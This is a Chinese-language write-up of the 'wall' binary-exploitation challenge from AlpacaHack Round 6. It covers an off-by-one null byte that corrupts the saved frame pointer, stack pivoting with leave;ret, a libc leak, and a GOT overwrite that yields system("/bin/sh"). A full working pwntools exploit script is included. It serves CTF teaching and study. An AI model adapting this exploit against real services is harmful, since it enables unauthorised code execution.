# wall Writeup

## 题目信息
- 比赛：AlpacaHack Round 6 (Pwn)
- 题目：wall
- 类别：pwn, linux
- 协议/端口：tcp / 9999
- 作者：ptr-yudai
- 附件：`wall`（ELF64, dynamically linked, not stripped）、`main.c`、`libc.so.6`、`Dockerfile`、`compose.yml`

## 题目源码

```c
#include <stdio.h>
#include <stdlib.h>

char message[4096];

void get_name(void) {
  char name[128];
  printf("What is your name? ");
  scanf("%128[^\n]%*c", name);
  printf("Message from %s: \"%s\"\n", name, message);
}

int main(int argc, char **argv) {
  setbuf(stdin, NULL);
  setbuf(stdout, NULL);
  setbuf(stderr, NULL);

  printf("Message: ");
  scanf("%4096[^\n]%*c", message);
  get_name();
  return 0;
}
```

程序先让你输入一条 `message`（写入全局数组），再让你输入一个 `name`（写入 `get_name` 的栈缓冲区），然后把两者用 `printf` 打印出来，最后退出。没有任何明显的“后门”函数，目标是读 `/flag*`。

## 保护与内存布局

`checksec`：

```
Arch:     amd64-64-little
RELRO:   Partial RELRO      <- GOT 可写（GOT overwrite 可行）
Stack:   No canary found    <- 栈溢出/单字节破坏不会被 canary 拦截
NX:      NX enabled
PIE:     No PIE (0x400000)  <- 程序自身地址固定，ROP gadget 地址已知
```

注意：现代 glibc（2.34+）已删除 `__libc_csu_init`，因此**本程序自身没有 `pop rdi; ret` 等 gadget**，只有 `ret`、`pop rbp; ret`、`leave; ret` 这类。要拿 shell 必须先泄露 libc 基址，再用 libc 里的 gadget。

关键符号地址（No PIE，固定）：

```
get_name           : 0x401176
main               : 0x4011d6
message (BSS)      : 0x404080    (4096 字节，到 0x405080=_end)
got.setbuf         : 0x404000
got.printf         : 0x404008
got.__isoc99_scanf : 0x404010
stdout (BSS FILE*) : 0x404040
stdin  (BSS FILE*) : 0x404050
stderr (BSS FILE*) : 0x404060
```

`get_name` 的关键反汇编（地址固定）：

```
0x401196: lea  rax,[rbp-0x80]      ; name 缓冲区首地址 = rbp-0x80
...        mov  rsi,rax            ; scanf 的写入目标 = rbp-0x80
           ... call scanf           ; ★ 把数据写到 [rbp-0x80]
0x4011b1: lea  rax,[rbp-0x80]      ; name = rbp-0x80
...        mov  rsi,rax            ; printf 的 %s(name) 参数 = rbp-0x80
           ... call printf          ; ★ 打印 [rbp-0x80] 处的字符串
0x4011d4: leave ; 0x4011d5: ret
main 的 0x401261: leave ; 0x401262: ret
```

也就是说：**只要能控制 `rbp`，再跳到 `0x401196` 就能让 `scanf` 往任意地址写；跳到 `0x4011b1` 就能把任意地址当字符串打印出来**（泄露）。这正是本解法的核心。

可用 gadget（程序内）：

```
ret          : 0x40101a
pop rbp; ret : 0x40115d
leave; ret   : 0x401261 (main 尾部) / 0x4011d4 (get_name 尾部)
```

## 漏洞：off-by-one null byte（saved rbp 被改写）

`scanf("%128[^\n]%*c", name)` 的宽度 `128` 表示最多读 128 个非换行字符，但 `scanf` 读字符串时**无论宽度多少都会强制追加一个 `'\0'` 终止符**。因此当输入恰好 128 个字符时，会向 `name[128]`（缓冲区之外 1 字节）写一个 `0x00`。

`get_name` 栈布局（IDA 风格）：

```
-0x80  name[128]          <-- scanf 写入区
 0x00  saved rbp (main 的)  <-- off-by-one 的 0x00 落在这里
 0x08  return address (回 main)
```

所以这一字节正好覆盖了 **`get_name` 保存的 `rbp`（即 `main` 的 `rbp`）的最低字节**，把它改成 `0x00`。这就是经典的 **off-by-null / frame-pointer overwrite**。

> `message` 那边的 `scanf("%4096[^\n]%*c", message)` 同样存在 off-by-one（`message` 恰好 4096 字节、且位于 BSS 末尾），但越界那 1 字节落在 BSS 之外，且 `message` 之后没有可利用的目标，故 `message` 侧不单独利用；`message` 的真正用途是**作为可控的 ROP 数据载体**（见下）。

## `leave; ret` 与栈迁移原理

`leave` 等价于 `mov rsp, rbp ; pop rbp`。

正常流程：`get_name` 的 `leave;ret` 恢复 `main` 的 `rbp`（被改成最低字节 0），返回 `main`；`main` 再 `leave;ret`：
- `mov rsp, rbp` → `rsp = main_rbp & 0xffffffffffffff00`（被 0 化的值，通常指向**更低**的地址）
- `pop rbp` → 从该地址弹一个值到 `rbp`
- `ret` → 跳到 `[rsp+8]` 处的值

被 0 化后的 `rsp` 会向**低地址**（`get_name` 栈帧所在方向）偏移，而那里正是我们可控的 `name[128]` 缓冲区。因此 `main` 返回时，会把 `name` 缓冲区里的数据当成返回地址 / ROP 链来用。

由于 `main` 入口处 `rsp` 的最低字节只有 16 种对齐取值（16 字节对齐），所以被 0 化后落点也是有限的几种。经测试（gdb 跟踪 `main` 的 `ret`），落点与 `rsp` 最低字节的关系大致如下（落进 `name` 的就有 ROP 机会）：

```
rsp&0xff ∈ {0x40,0x50,0x60,0x70,0x80,0x90,0xa0}  -> 落入 name 的 ret-sled，可 ROP
0x30      -> 落到 name[120]，rbp 未正确设置（本解法失效，需重试）
其余      -> 落到 name 之外，崩溃/无限 ret
```

所以**单次成功率约 7/16**，外层套一个 `while True` 重连即可。为提高鲁棒性，把 `name` 不用的部分全部铺成 `ret`（`ret-sled`），这样无论落在 sled 的哪个 8 字节对齐位置，都会一路滑到真正的 ROP 头部。

## 攻击总览（作者想定解：GOT overwrite，避免把栈迁到 BSS）

1. **Stage 1（`message`，全局缓冲区）**：写入一长串 `ret`，末尾放 `pop rbp; ret` + `&got.setbuf + 0x80` + `0x401196`（`scanf` 写入桩）。
2. **Stage 2（`name`，栈缓冲区 + off-by-one）**：128 字节，前段 `ret`-sled，末尾放 `pop rbp; ret` + `&got.printf + 0x80` + `0x4011b1`（`printf` 泄露桩）。off-by-one 把 `main` 的 `saved rbp` 最低字节改 0。
3. `get_name` 正常打印一次后返回 `main`；`main` 的 `leave;ret` 把 `rsp` 迁到 `name` 的 ret-sled，滑到 `pop rbp; ret`，令 `rbp = &got.printf + 0x80`，再跳 `0x4011b1`。
4. **泄露 libc**：`0x4011b1` 用 `rbp-0x80 = &got.printf` 作为 `%s(name)` 参数调用 `printf`，于是打印出 `got.printf` 里已解析好的 libc `printf` 地址（6 字节）。据此算出 libc 基址。
5. 泄露后 `get_name` 的 `leave;ret` 再迁栈：`rbp` 此时是 `&got.printf+0x80`，`[rbp]` / `[rbp+8]` 落进 `message` 缓冲区（`0x404088 = message+8`）。于是 `rsp` 滑过 `message` 的 ret-sled，到 `pop rbp; ret` + `&got.setbuf+0x80` + `0x401196`，令 `rbp = &got.setbuf + 0x80`，再跳 `0x401196`。
6. **GOT overwrite**：`0x401196` 以 `rbp-0x80 = &got.setbuf` 为目标调用 `scanf`，我们再发一串数据，由 `scanf` 直接写到 GOT 区：
   - `got.setbuf (0x404000) = libc system`
   - `got.printf (0x404008) = main`（让之后的 `printf` 调用回到 `main`）
   - `0x404010..0x404038 = 0`（覆盖 `scanf@got` 及中间填充）
   - `stdout (0x404040) = &_IO_2_1_stdout_`，`0x404048 = 0`
   - `stdin  (0x404050) = &_IO_2_1_stdin_`，`0x404058 = 0`
   - `stderr (0x404060) = libc 中 "/bin/sh" 的地址`
7. `scanf` 返回后继续执行到 `0x4011b1` 的 `printf`，而 `printf@got` 已被改成 `main` → 实际**跳回 `main`**。`main` 重新跑 `setbuf(stdin,NULL); setbuf(stdout,NULL); setbuf(stderr,NULL);`，但此时 `setbuf@got = system`：
   - `system(stdin)`：`stdin` 指向真正的 `_IO_2_1_stdin_`，作为命令串解析失败，安全返回；
   - `system(stdout)`：同理安全返回；
   - `system(stderr)`：`stderr` 已被改成 `"/bin/sh"` 的地址 → **`system("/bin/sh")` 拿到 shell**！
8. `cat /flag*` 读 flag。

> 为什么不直接把栈迁到 `message`(BSS) 然后直接 `system("/bin/sh")`？因为 `printf` 内部会消耗**超过 4KB** 的栈，BSS 缓冲区只有 4096 字节，栈会越过 `message` 落到只读段而 SIGSEGV。GOT overwrite 方案**完全不依赖大栈空间**调用 `system`，绕开了这个“BSS 栈尺寸限制”的坑（flag 字面也提示了：pivoting to BSS is tricky due to stack size limit）。

## 关键偏移（本附件 libc = glibc 2.35, Ubuntu 22.04）

```
libc.system       : 0x50d70
libc.printf       : 0x606f0     (泄露用)
libc.funlockfile  : 0x62050     (rdi 可能残留此值，备用泄露)
libc._IO_2_1_stdout_ : 0x21b780
libc._IO_2_1_stdin_  : 0x21aaa0
libc._IO_2_1_stderr_ : 0x21b6a0
libc "/bin/sh"    : 0x1d8678
libc pop rdi; ret : 0x2a3e5
libc pop rbp; ret : 0x2a2e0
```

## Exploit（pwntools，想定解）

```python
#!/usr/bin/env python3
from pwn import *

elf  = ELF('./wall')
libc = ELF('./libc.so.6')

HOST = os.getenv('HOST', 'target')
PORT = int(os.getenv('PORT', '9999'))

# 程序内固定 gadget / 桩地址
RET        = 0x40101a
POP_RBP    = 0x40115d
SCANF_STUB = 0x401196   # 以 [rbp-0x80] 为目标调 scanf
PRINTF_STUB= 0x4011b1   # 以 [rbp-0x80] 为 %s(name) 调 printf

def attack():
    io = remote(HOST, PORT)

    # ---- Stage 1: message (全局缓冲区) ----
    # 末尾 ROP: pop rbp; ret -> &got.setbuf+0x80 -> 0x401196(scanf 写 GOT)
    rop1 = p64(POP_RBP) + p64(elf.got['setbuf'] + 0x80) + p64(SCANF_STUB)
    msg  = p64(RET) * ((4096 - len(rop1)) // 8) + rop1
    assert b'\n' not in msg
    io.sendlineafter(b'Message: ', msg)

    # ---- Stage 2: name (栈缓冲区, 128 字节 -> 触发 off-by-one) ----
    # 末尾 ROP: pop rbp; ret -> &got.printf+0x80 -> 0x4011b1(printf 泄露)
    rop2 = p64(POP_RBP) + p64(elf.got['printf'] + 0x80) + p64(PRINTF_STUB)
    name = p64(RET) * ((0x80 - len(rop2)) // 8) + rop2
    assert len(name) == 0x80 and b'\n' not in name
    io.sendlineafter(b'name? ', name)

    # 先收掉 get_name 正常打印的那一行 "Message from <name>: ..."
    io.recvline()
    # 再收泄露那一行：Message from <6B printf地址>: "<message>"
    try:
        leak = io.recvuntil(b': "', timeout=1)
    except Exception:
        io.close()
        return False
    idx = leak.find(b'from ')
    if idx < 0:
        io.close()
        return False
    data = leak[idx + len(b'from '):][:6]
    if len(data) < 6:
        io.close()
        return False
    libc.address = u64(data.ljust(8, b'\x00')) - libc.symbols['printf']
    if libc.address & 0xfff or (libc.address >> 40) != 0x7f:
        io.close()
        return False
    log.success('libc base = %#x', libc.address)

    # ---- Stage 3: 由 scanf 写 GOT (dest = &got.setbuf) ----
    payload  = p64(libc.symbols['system'])                 # got.setbuf -> system
    payload += p64(elf.symbols['main'])                     # got.printf -> main
    payload += p64(0) * 6                                   # got.scanf + 填充
    payload += p64(libc.symbols['_IO_2_1_stdout_']) + p64(0) # stdout
    payload += p64(libc.symbols['_IO_2_1_stdin_'])  + p64(0) # stdin
    payload += p64(next(libc.search(b'/bin/sh\x00')))        # stderr -> "/bin/sh"
    assert b'\n' not in payload
    io.sendline(payload)

    # 此时 printf@got=main 会把执行流带回 main，
    # main 的 setbuf(stderr,NULL) 实为 system("/bin/sh")
    io.sendline(b'cat /flag*')
    io.interactive()
    return True

if __name__ == '__main__':
    while not attack():
        log.warning('pivot 未中，重连重试...')
```

成功后 shell 里 `cat /flag*` 即可读到 flag（形如 `Alpaca{***REDACTED***}`）。

## 备注 / 其它可行解法

- **更简单的栈迁移到 BSS 解法**（参赛者 yaru 的版本）：利用 `off-by-one` 把 `main` 的 `rbp` 改写为 `&message + 偏移`，配合 `leave;ret` 把 `rsp` 直接迁到 `message`，在 `message` 里布 ROP；泄露靠 `main` 返回时 `rdi` 残留的 `funlockfile`(libc) 地址，直接 `call printf@plt` 即可拿到 libc 基址（`libc.base = leak - 0x62050`），再 `pop rdi; "/bin/sh"; system`。这种解法更短，但要小心 `printf` 栈消耗越过 4KB 的问题，迁移点需选在 `message` 中段并仍需 1/16 量级的重试。
- 整个利用的关键都在“off-by-one 改写 `saved rbp` 的最低字节为 0”，然后利用 `leave;ret` 的双重栈迁移把执行流引导进我们可控的 `name`/`message` 缓冲区做 ROP。
- libc 版本必须与目标一致（本题为 glibc 2.35）。调试时建议用 `pwninit` 生成 `wall_patched`，本地用同一份 `libc.so.6` 调试。

## 参考来源

- 官方 writeup（作者 ptr-yudai）：<https://ptr-yudai.hatenablog.com/entry/2024/11/03/233033>
- 题目主页 / writeups 列表：<https://alpacahack.com/challenges/wall/writeups>
- 另一份 Round 6 writeup（tan90909090）：<https://tan.hatenadiary.jp/entry/2024/11/03/210313>
- 简短 BSS 迁移解法（yaru）：<https://pastebin.com/XKHz12pU>